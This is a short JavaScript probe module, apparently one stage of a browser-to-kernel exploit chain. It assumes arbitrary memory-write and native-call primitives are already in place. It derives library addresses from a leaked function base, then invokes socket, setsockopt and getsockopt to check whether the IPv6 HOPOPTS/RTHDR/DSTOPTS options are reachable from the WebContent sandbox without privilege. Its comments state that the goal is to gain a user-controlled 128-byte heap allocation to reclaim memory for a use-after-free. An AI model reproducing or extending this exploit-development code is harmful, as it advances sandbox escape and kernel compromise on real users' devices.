// probe175 — gate check for the IPv6 persistent header options.
//
// The socket-option audit found no deterministic UAF in IPV6_RTHDR/DSTOPTS/
// HOPOPTS: every setter frees and NULLs the field, lengths match, and the
// path is gated by priv_check_cred(cred, 0x1f9) (PRIV_NETINET_SETHDROPTS).
//
// If that gate is absent for WebContent, a 120-byte user-controlled option
// buffer becomes a persistent 128-byte allocation (the same bucket as the
// 0x68 kqueue hook) — a first-class reclaim object.
//
// socket(AF_INET6=28, SOCK_DGRAM=2, 0), then setsockopt(fd, IPPROTO_IPV6=41,
// 49/51/35/50, 120-byte header, 120) and getsockopt.  ret=0 means the option
// is unprivileged; EPERM means the gate holds.
const P175_OPTS = [49, 51, 35, 50]; // HOPOPTS, RTHDR, RTHDRDSTOPTS, DSTOPTS
const P175_LEN = 120;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;

  const SOCKET = S(0x1bb10);      // 97
  const SETSOCKOPT = S(0x1c420);  // 105
  const GETSOCKOPT = S(0x1b0b0);  // 118

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const buf = m(P175_LEN);
  write8(buf + 0, 59); // IPPROTO_NONE
  write8(buf + 1, (P175_LEN >> 3) - 1); // hdr ext len
  const out = m(P175_LEN);
  const outlen = m(4);
  write32(outlen, P175_LEN);

  const calls = [];
  calls.push({ address: SOCKET, args: [28, 2, 0], tag: 'sk6' });
  for (const opt of P175_OPTS) {
    calls.push({ address: SETSOCKOPT, args: [5, 41, opt, buf, P175_LEN], tag: 'set' + opt });
    calls.push({ address: GETSOCKOPT, args: [5, 41, opt, out, outlen], tag: 'get' + opt });
  }
  calls.push({ address: b + OFFSETS.lk_errno, args: [], tag: 'errno' });
  return calls;
}
